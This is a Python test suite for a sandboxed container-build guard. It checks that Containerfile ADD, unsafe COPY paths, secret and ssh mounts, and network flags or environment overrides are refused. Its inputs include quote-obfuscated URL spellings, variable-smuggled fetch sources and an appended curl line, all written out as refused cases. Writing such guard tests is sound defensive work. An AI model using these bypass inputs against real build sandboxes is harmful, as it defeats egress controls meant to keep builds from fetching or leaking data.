    def test_the_builder_removes_quotes_before_it_reads_a_source_so_quotes_and_every_decoding_step_are_refused(self):
        """External review S-P3-4: `ADD http:"//"127.0.0.1:9/x /y` fetches (the builder strips the shell quotes first) while the guard saw no `://`. The class is closed instead of the spelling: ADD is refused whole, and a COPY
        is plain relative paths in a closed character set."""
        forms = ['http:"//"127.0.0.1:9/x', "http:'//'127.0.0.1:9/x", '"http:"//127.0.0.1:9/x', 'http:/"/"127.0.0.1:9/x', 'ht"tp"://127.0.0.1:9/x', "'http://127.0.0.1:9/x'", '"http://127.0.0.1:9/x"',
                 'http:\\/\\/127.0.0.1:9/x', 'http:$SLASH$SLASH127.0.0.1:9/x']
        for form in forms:
            for instruction in ('ADD', 'COPY'):
                text = f'FROM scratch\n{instruction} {form} /y\n'
                with self.subTest(instruction=instruction, form=form):
                    self.assertTrue(box.containerfile_problem(text.encode()), text)
                    self.assertRefused(self.containerfile_build(text), 'Containerfile')
        self.assertIn('ADD', box.containerfile_problem(b'FROM scratch\nADD a /b\n'))

    def test_add_is_refused_whole_and_a_copy_is_plain_relative_paths_in_a_closed_set(self):
        two = 'FROM scratch AS a\nFROM scratch\n'
        for line in ('ADD a /b', 'ADD --chown=0:0 a /b', 'ADD --link a /b', 'add a /b', 'ONBUILD ADD a /b', 'ADD ["a", "/b"]', 'ADD a.tar.gz /b/', 'ADD context/file.txt /file.txt'):
            with self.subTest(line):
                self.assertIn('ADD', box.containerfile_problem(f'{two}{line}\n'.encode()) or '', line)
        for line in ('COPY node /node', 'COPY pw /pw', 'COPY a b /dest/', 'COPY dir/sub/file.txt /dir/file.txt', 'COPY a.b-c_d /x', 'COPY --from=a out/bin /bin', 'COPY --from=a --chown=0:0 --chmod=644 --link x y',
                     'COPY a relative/dest', 'ONBUILD COPY a /b'):
            with self.subTest(line):
                self.assertIsNone(box.containerfile_problem(f'{two}{line}\n'.encode()), line)
        for line in ('COPY /abs /x', 'COPY ./a /x', 'COPY . /x', 'COPY a/../b /x', 'COPY .. /x', 'COPY a /x/..', 'COPY a ../x', 'COPY a:b /x', 'COPY a@b /x', 'COPY *.txt /x', 'COPY a? /x', 'COPY [a] /x', 'COPY a /x y',
                     'COPY "a" /x', "COPY 'a' /x", 'COPY a "/x"', 'COPY a$B /x', 'COPY ${A} /x', 'COPY a\\ b /x', 'COPY a', 'COPY', 'COPY --from=a', 'COPY a --chown=0:0 /x', 'COPY a //x', 'COPY a /',
                     'COPY a /x#y', 'COPY a /x;y', 'COPY a /x|y', 'COPY a /x&y', 'COPY a /x`y`', 'COPY a /x(y)', 'COPY a /x{y}', 'COPY a /x<y', 'COPY a /x>y', 'COPY a /xé', 'COPY a /x%41', 'COPY a /x~', 'COPY a /x!',
                     'COPY a /x=y', 'COPY a /x,y', 'COPY a /x+y', 'COPY repo.git /x', 'COPY a repo.git'):
            with self.subTest(line):
                self.assertTrue(box.containerfile_problem(f'{two}{line}\n'.encode()), line)

    def test_no_other_decoding_step_of_the_builder_reaches_an_instruction_the_lane_judges(self):
        """Variables (ARG, ENV), ONBUILD, SHELL and the escape directive: a `$` or a backslash never survives on a line the guard judges for what it fetches, ONBUILD is read through, and the escape directive is refused."""
        two = 'FROM scratch AS a\nFROM scratch\n'
        for text in (f'{two}ARG SRC=http://x/y\nCOPY $SRC /y\n', f'{two}ENV SRC=x\nCOPY ${{SRC}} /y\n', f'{two}ARG BASE=scratch\nFROM $BASE\n', f'{two}ARG BASE=scratch\nFROM ${{BASE}}\n',
                     f'{two}ARG S=a\nCOPY --from=$S x /y\n', f'{two}ARG M=type=ssh\nRUN --mount=$M true\n', f'{two}ONBUILD ADD http://x/y /y\n', f'{two}ONBUILD COPY "a" /y\n', f'{two}ONBUILD FROM x\n',
                     '# escape=`\nFROM scratch\n', f'{two}ARG X\nFROM x$X\n'):
            with self.subTest(text):
                self.assertTrue(box.containerfile_problem(text.encode()), text)
        for text in (f'{two}ARG A=1\nENV B=2\nLABEL c=d\nWORKDIR /w\nUSER 0\nSHELL ["/bin/sh", "-c"]\nCMD ["true"]\n', f'{two}ONBUILD COPY a /y\n'):
            self.assertIsNone(box.containerfile_problem(text.encode()), text)         # instructions that fetch nothing are not the lane's to judge

    def test_stage_names_are_compared_exactly_and_an_uppercase_letter_in_one_is_refused(self):
        """The guard does not fold case: `AS Src` with `--from=src` passed, and whether the builder folds a stage name the same way is not something the lane relies on. An uppercase letter in an `AS` name, in a
        `--from` reference, in a `FROM` stage reference or in `scratch` is refused, and a name is compared as written."""
        for text in ('FROM scratch AS Src\nFROM scratch\nCOPY --from=src a /b\n', 'FROM scratch AS Src\nFROM scratch\nCOPY --from=Src a /b\n', 'FROM scratch AS src\nFROM scratch\nCOPY --from=Src a /b\n',
                     'FROM scratch AS SRC\nFROM scratch\nRUN --mount=type=bind,from=src,source=/,target=/ctx,ro true\n', 'FROM scratch AS src\nFROM scratch\nRUN --mount=type=bind,from=SRC,source=/,target=/ctx,ro true\n',
                     'FROM scratch AS Src\nFROM src\n', 'FROM scratch AS src\nFROM Src\n', 'FROM SCRATCH\n', 'FROM Scratch AS a\n', 'FROM scratch AS aB\nFROM scratch\nCOPY --from=ab a /b\n'):
            with self.subTest(text):
                self.assertTrue(box.containerfile_problem(text.encode()), text)
        for text in ('FROM scratch AS src\nFROM scratch\nCOPY --from=src a /b\n', 'from scratch as src\nfrom src\ncopy --from=src a /b\n', 'FROM scratch AS a1.b-c_d\nFROM a1.b-c_d\n'):
            self.assertIsNone(box.containerfile_problem(text.encode()), text)
        committed = (DASHBOARD / 'images' / 'Containerfile.browsers').read_text()
        names = re.findall(r'^FROM\s+\S+\s+AS\s+(\S+)', committed, re.MULTILINE | re.IGNORECASE)
        self.assertEqual(names, ['src'])                                     # the committed stage names are lower case already
        self.assertIsNone(box.containerfile_problem(committed.encode()))

    def test_a_numeric_from_is_bounded_by_the_stages_before_it_and_mount_keys_are_read_in_any_case(self):
        two = 'FROM scratch AS a\nFROM scratch AS b\n'
        for text in (f'{two}COPY --from=0 x /y\n', f'{two}COPY --from=a x /y\n', f'{two}RUN --mount=type=bind,from=0,source=/,target=/ctx,ro true\n',
                     f'{two}RUN --mount=TYPE=bind,FROM=a,SOURCE=/,TARGET=/ctx,RO true\n', f'{two}RUN --mount=Type=bind,From=a,Source=/,Target=/ctx,ro true\n'):
            with self.subTest(text):
                self.assertIsNone(box.containerfile_problem(text.encode()), text)
        for text in (f'{two}COPY --from=1 x /y\n', f'{two}COPY --from=b x /y\n', f'{two}COPY --from=2 x /y\n', f'{two}COPY --from=00001 x /y\n', f'{two}RUN --mount=type=bind,from=1,source=/,target=/ctx,ro true\n',
                     f'{two}RUN --mount=TYPE=SSH true\n', f'{two}RUN --mount=Type=Secret,id=x true\n', f'{two}RUN --mount=type=bind,FROM=b,source=/,target=/ctx,ro true\n'):
            with self.subTest(text):
                self.assertTrue(box.containerfile_problem(text.encode()), text)

    def test_a_copy_from_must_name_an_earlier_stage_and_a_run_mount_must_not_fetch(self):
        base = 'FROM scratch AS src\nCOPY a /a\nFROM scratch\n'
        for line in ('COPY --from=docker.io/library/ubuntu /etc /x', 'COPY --from=ubuntu:latest a /a', 'COPY --from=$STAGE a /a', 'COPY --from=later a /a', 'COPY --from a /a',
                     'COPY --chown=0:0 --from=quay.io/x/y@sha256:' + 'a' * 64 + ' a /a',
                     'RUN --mount=type=secret,id=x true', 'RUN --mount=type=ssh true', 'RUN --mount=type=bind,from=docker.io/library/ubuntu,target=/c true',
                     'RUN --mount=type=bind,from=ubuntu:latest,target=/c true', 'RUN --mount=type=bind,source=https://example.com/x,target=/c true', 'RUN --mount=type=bind,from=$STAGE,target=/c true',
                     'RUN --mount=type=weird,target=/c true', 'RUN --device=/dev/fuse true', 'RUN --mount=type=tmpfs,target=/t --device=/dev/fuse true', 'RUN --unknown=1 true'):
            with self.subTest(line):
                self.assertTrue(box.containerfile_problem(f'{base}{line}\n'.encode()), line)
        for line in ('COPY --from=src a /a', 'COPY --from=0 a /a', 'COPY --chown=0:0 --from=src a /a', 'COPY a /a',
                     'RUN --mount=type=bind,from=src,source=/,target=/ctx,ro true',
                     'RUN --mount=type=bind,from=src,source=/,target=/ctx,ro <<\'SCRIPT\'\ntrue\nSCRIPT'):
            with self.subTest(line):
                self.assertIsNone(box.containerfile_problem(f'{base}{line}\n'.encode()), line)

    def test_the_committed_containerfiles_of_images_py_pass_and_still_have_their_mount(self):
        """What images.py builds from is not refused: the pinned FROM, COPY into a `scratch` stage and `RUN --mount=type=bind,from=<stage>` of the browsers image."""
        for name in ('Containerfile.userspace', 'Containerfile.browsers'):
            data = (DASHBOARD / 'images' / name).read_bytes()
            with self.subTest(name):
                self.assertIsNone(box.containerfile_problem(data), name)
        browsers = (DASHBOARD / 'images' / 'Containerfile.browsers').read_text()
        self.assertIn('RUN --mount=type=bind,from=src,', browsers)
        self.assertIn('FROM scratch AS src', browsers)

    def test_a_containerfile_without_a_forbidden_word_and_with_plain_instructions_is_built(self):
        for label, text in {'plain': 'FROM scratch\nRUN true\n', 'mount': 'FROM scratch AS src\nFROM scratch\nRUN --mount=type=bind,from=src,source=/,target=/ctx,ro true\n',
                            'a comment': 'FROM scratch\n# RUN true\nRUN true\n', 'copy': 'FROM scratch AS src\nFROM scratch\nCOPY --from=src a /b\n',
                            'a label': 'FROM scratch\nLABEL a="b"\n', 'crlf': 'FROM scratch\r\nRUN true\r\n', 'a pinned from': f'FROM {self.PIN}\nRUN true\n'}.items():
            with self.subTest(label):
                self.assertAllowed(self.containerfile_build(text, 'ok-' + label.replace(' ', '-')))

    def test_a_link_or_a_too_large_containerfile_is_refused(self):
        os.symlink(self.cf, self.top + '/link')
        self.assertRefused(['build', '--pull=never', '--network=none', '--tag', BUILD_TAG, '--file', self.top + '/link', self.top])
        pathlib.Path(self.top + '/big').write_text('FROM x\n' + '# padding\n' * (box.CONTAINERFILE_LIMIT // 10 + 1))
        self.assertRefused(['build', '--pull=never', '--network=none', '--tag', BUILD_TAG, '--file', self.top + '/big', self.top], 'Containerfile')



class TheCommandsThatRefuse(BoundedTestCase):
    """`box.py image build KIND` and `box.py refresh-docs ...` run through the confined egress relay; pasta, direct network flags and env overrides still refuse."""

    def setUp(self):
        self.s = Scratch().__enter__()
        self.addCleanup(self.s.__exit__, None, None, None)

    def test_image_build_uses_confined_egress_relay_for_both_kinds(self):
        calls, relays = [], []

        class FakeRelay:
            def __init__(self, box_mod, step_name, session, *, with_build_shim=False):
                self.step_name = step_name
                self.with_build_shim = with_build_shim
                self.build_network_arg = '--network=ns:/run/user/1000/netns/netns-deadbeef'
                self.shim_port = 18080

            def __enter__(self):
                relays.append((self.step_name, self.with_build_shim))
                return self

            def __exit__(self, *exc):
                return False

        self.s.images.build = lambda kind, **kw: calls.append((kind, kw['egress'])) or {'id': IMAGE}
        with mock.patch.object(egress, 'RelaySession', FakeRelay), \
                mock.patch.object(box, 'check_install_tree', lambda *a, **kw: None):
            for kind in ('userspace', 'browsers'):
                with self.subTest(kind=kind):
                    status, out, err = run_main(['image', 'build', kind])
                    self.assertEqual(status, 0, err)
                    self.assertIn(f'build {kind}: ok id={IMAGE}', out)
        self.assertEqual(relays, [('image-build-userspace', True), ('image-build-browsers', True)])
        self.assertEqual([c[0] for c in calls], ['userspace', 'browsers'])
        for _, build_egress in calls:
            self.assertEqual(build_egress.network, '--network=ns:/run/user/1000/netns/netns-deadbeef')
            self.assertTrue(build_egress.canary)
            self.assertIn('http_proxy=http://127.0.0.1:18080', build_egress.proxy_args)

    def test_image_build_refuses_when_toolchain_persistent_dir_fails(self):
        with mock.patch.object(self.s.toolchain, 'persistent_dir', side_effect=self.s.toolchain.CheckError('no persistent')):
            status, out, err = run_main(['image', 'build', 'browsers'])
        self.assertEqual((status, out), (1, ''))
        self.assertIn('no persistent', err)

    def test_refresh_docs_delegates_to_svelte_docs_main_after_sandbox_check(self):
        for argv in ([], ['--help'], ['--app-lock', '/x', '--sv-version', '1.7.1']):
            with self.subTest(argv=argv):
                self.s.svelte_docs.main_calls.clear()
                status, _, err = run_main(['refresh-docs', *argv])
                self.assertEqual(status, 0, err)
                self.assertEqual(self.s.svelte_docs.main_calls, [['refresh', *argv]])

    def test_run_canary_starts_no_listener_and_no_host_process_besides_its_one_box(self):
        """When called without `node_root`, `run_canary` runs only the `canary-none` box and starts no listener."""
        self.s.ready(repo=False)
        self.s.set_conf({'stdout': 'env_canary=1\nproxy=0\n'})
        box.run_canary(IMAGE)
        verbs = [call['args'][0] for call in self.s.calls() if call['args']]
        self.assertNotIn('unshare', verbs)
        self.assertEqual(len([r for r in self.s.runs()]), 1)
        self.assertEqual(self.s.containers(), {})

    def test_the_commands_that_need_no_network_are_not_refused_for_a_network(self):
        calls = []
        self.s.images.verify = lambda kind, **kw: calls.append(kind) or {'id': 'y'}
        for kind in ('userspace', 'browsers'):
            status, out, err = run_main(['image', 'verify', kind])
            self.assertEqual((status, calls[-1]), (0, kind), err)
            self.assertNotIn(RELAY, err)

    def test_a_flag_or_a_word_that_asks_for_a_network_is_a_usage_error_not_a_way_in(self):
        for argv in (['image', 'build', 'userspace', '--network=pasta'], ['image', 'build', 'userspace', '--allow-network'], ['image', '--network', 'build', 'userspace'],
                     ['image', 'build', 'network'], ['run', 'resolve', '--', '/opt/node/bin/npm', 'install'],
                     ['run', 'refresh-install', '--', '/opt/node/bin/node'], ['run', 'canary-pasta', '--', '/bin/bash']):
            with self.subTest(argv=argv):
                status, _, err = run_main(argv)
                self.assertNotEqual(status, 0)
                self.assertEqual(self.s.runs(), [])

    def test_no_environment_variable_re_enables_a_networked_step(self):
        names = ('OC_BOX_NETWORK', 'OC_ALLOW_NETWORK', 'OC_PASTA', 'OC_EGRESS', 'OC_EGRESS_RELAY', 'OC_NETWORKED', 'OC_BUILD_NETWORK', 'OC_SANDBOX_EGRESS', 'OC_PRD_L1')
        spec = box.RunSpec('canary-pasta', IMAGE, ('/bin/bash', '-c', 'true'), ())
        with mock.patch.dict(os.environ, {name: '1' for name in names}):
            with self.assertRaises(box.BoxError):
                box.build_run_args(spec, repo_root=self.s.repo, persistent=self.s.base, node_root=self.s.node, session=SID)
            with self.assertRaises(box.BoxError):
                box.build_run_args(box.RunSpec('resolve', IMAGE, ('/opt/node/bin/npm',), ()), repo_root=self.s.repo, persistent=self.s.base, node_root=self.s.node, session=SID)

    def test_the_module_reads_no_environment_variable_that_names_a_network(self):
        """box.py reads its environment in a few named places (the kill switch, the scratch directory, the container's own variables); none names a network, a relay or a step."""
        tree = ast.parse((DASHBOARD / 'box.py').read_text(encoding='utf-8'))
        names = set()
        for node in ast.walk(tree):
            if isinstance(node, ast.Constant) and isinstance(node.value, str) and re.fullmatch(r'OC_[A-Z0-9_]+', node.value):
                names.add(node.value)
        self.assertEqual([n for n in sorted(names) if re.search(r'NET|PASTA|EGRESS|RELAY|STEP|BUILD|ALLOW', n)], [])


class ThePastaMachineryIsGone(BoundedTestCase):
    """Removed, not switched off: nothing of it can be called, patched back or found by name (the relay PR brings the network it needs and has it reviewed again)."""

    GONE = ('pasta_network', 'pasta_options', 'bound_pasta_options', 'default_route_interfaces', 'NETWORK_PASTA', 'PASTA_NETWORK_MODE', 'PROC_NET_ROUTE', 'PROC_NET_IPV6_ROUTE',
            'bind_build_network', 'netns_directory', 'netns_path_problem', 'NETNS_NAME', 'canary_script', 'canary_script_pattern', 'record_canary_addresses', 'canary_host_addresses',
            'open_canary_listener', 'listener_addresses', 'WildcardHost', 'CANARY_WILDCARD_LISTENER', 'CANARY_WILDCARD_SHA256', 'CANARY_CONTROL_ADDRESS', 'CANARY_HOST_PROBES',
            'CANARY_GATEWAY_PROBES', 'CANARY_EXTRA_PROBES', 'PROBE_KINDS', 'PROBE_KEY', 'HOST_PROBE_KEY', 'probe_keys', 'host_probe_keys', 'IPV6_ENTRY', 'unusable_ipv6_entries',
            'INTERFACE_NAME', 'canary_bound_interfaces')

    def test_none_of_these_names_exists_in_box_py(self):
        for name in self.GONE:
            with self.subTest(name=name):
                self.assertFalse(hasattr(box, name))

    def test_the_canary_has_one_box_and_its_script_probes_no_network(self):
        self.assertTrue(hasattr(box, 'CANARY_SCRIPT'))
        for word in ('/dev/tcp', 'probe', 'pasta', 'timeout 4', '__PORT__', '__CONTROL__', '__HOSTPROBES__', 'if_inet6', 'ipv6_route', '/proc/net/route'):
            self.assertNotIn(word, box.CANARY_SCRIPT, word)
        self.assertIn('nics=', box.CANARY_SCRIPT)
        self.assertEqual(box.check_command('canary-none', ('/bin/bash', '-c', box.CANARY_SCRIPT)), None)
        refused(self, box.check_command, 'canary-none', ('/bin/bash', '-c', box.CANARY_SCRIPT + '\ncurl http://x\n'))
        refused(self, box.check_command, 'canary-none', ('/bin/bash', '-c', 'true'))

    def test_the_host_runner_runs_only_the_old_listener_hook_of_images_py_and_nothing_wildcard(self):
        """`images.CanaryListener` (S1) still asks the host runner for its own pinned listener: the hook stays (unreachable: only a build starts it, and a build refuses); the wildcard one does not exist."""
        self.assertEqual(box.CANARY_LISTENER_SHA256, 'a0242889c42e849bb712142cae78119b235575322e4ced069467bf51b93f071f')
        self.assertTrue(hasattr(box.HostRunner, 'canary_listener'))


class NoProductFileWritesANetworkWordButTheOnesListed(BoundedTestCase):
    """A scan, to go with the behavioural tests: every string constant of every product file of the lane (tools/dashboard/*.py, not tests/) that names a network (`--network`, `--net`, `pasta`, `slirp4netns`) is one
    of these. A new place that writes `--network=<something else>` or `pasta:...` is a red test here, whatever it is called."""

    ALLOWED = {
        'box.py': {
            '--network=none', '--network=ns:', 'pasta', 'canary-pasta', '--network=pasta:--map-guest-addr,none', '--network', '--net',
            r'--net(work)?(=|\Z)', ' --network=', ' build --network=', '--pull=never', '--tag', '--file',
            ' --network words: `--network=none` or a recorded build egress shim netns is required)',
            'the build egress shim must be a running --network=none container',
        },
        'egress.py': {'--network=none', '--network=ns:', 'pasta'},
        'images.py': {'--network=none'},
        'gate.py': {'--network'},
    }
    PIECES = (re.compile(r'^direct network access is refused; reviewed egress relay paths are permitted \(docs/prds/prd_l1\.md\)'), re.compile(r'so boxes run with --network=none$'),
              re.compile(r'^[ (`]*(build )?--network=$'), re.compile(r'^ --network words: exactly one, '), re.compile(r'^a build reads one Containerfile from a file'))
    NETWORK_WORD = re.compile(r'--net(work)?\b|pasta|slirp4netns')

    def strings(self, path):
        tree = ast.parse(path.read_text(encoding='utf-8'))
        documentation = {id(n.value) for n in ast.walk(tree) if isinstance(n, ast.Expr) and isinstance(n.value, ast.Constant)}
        for node in ast.walk(tree):
            if isinstance(node, ast.Constant) and isinstance(node.value, str) and id(node) not in documentation and self.NETWORK_WORD.search(node.value):
                yield node.lineno, node.value

    def test_the_strings_that_name_a_network_are_the_listed_ones(self):
        scanned = 0
        for path in sorted(DASHBOARD.glob('*.py')):
            scanned += 1
            allowed = self.ALLOWED.get(path.name, set())
            for line, text in self.strings(path):
                with self.subTest(file=path.name, line=line, text=text[:60]):
                    self.assertTrue(text in allowed or any(p.search(text) for p in self.PIECES), f'{path.name}:{line} writes {text!r}')
        self.assertGreater(scanned, 5)


if __name__ == '__main__':
    unittest.main()
